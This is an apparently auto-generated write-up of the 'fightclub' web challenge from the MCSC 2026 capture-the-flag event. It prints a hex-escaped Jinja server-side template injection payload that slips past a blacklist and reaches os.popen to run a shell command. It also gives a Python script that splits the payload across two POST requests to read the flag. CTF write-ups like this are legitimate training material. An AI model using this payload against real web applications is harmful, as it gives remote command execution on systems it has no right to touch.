# fightclub

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FA9B041DE8F524D1`
> Repository: aymanbenayad/MCSC2026-CTF
> Original path: web/fightclub/solve/README.md
> Source: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/web/fightclub/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** MCSC 2026 CTF
**Difficulty:** 

## Description

Description: "" The file fightclub.py was provided.

## Concept

Description: "" The file fightclub.py was provided.

## Objective

Reproduce the documented solution for fightclub and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Writeup

## Tools

python, file

## Phases

### analysis: Writeup

The SSTi is possible using a fragmented payload, the first one will lead to a internal server error, but sending the second part will reveal the flag. Also the input is sanitized with a blacklist that we don't have. The SSTi payload that bypasses basic WAFs is {{request|attr('application')|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fbuiltins\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fimport\\x5f\\x5f')('os')|attr('popen')('cat flag\\x2etxt')

```python
import requests

s = requests.Session()
HOST = "127.0.0.1"
PORT = "1337"
url = f"http://{HOST}:{PORT}"

payload1_f1 =  "{{request|attr('application')|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fbuiltins\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fimport\\x5f\\x5f')('os')|attr('popen')('cat flag\\x2etxt')|attr('read')() ~ \""
payload1_f2 = 'A'

payload2_f1 = '" }}'
payload2_f2 = 'B'

s.post(f'{url}/fight', data={'fighter1': payload1_f1, 'fighter2': payload1_f2})

s.post(f'{url}/fight', data={'fighter1': payload2_f1, 'fighter2': payload2_f2})

response = s.get(url)
print(response.text)
```

**Expected:** reveal the flag.

## Source

- Repository: `aymanbenayad/MCSC2026-CTF`
- Path: `web/fightclub/solve/README.md`
- Commit: `5aa8c46c6475c32779b0983423874246b7aa6ff8`
- URL: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/web/fightclub/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
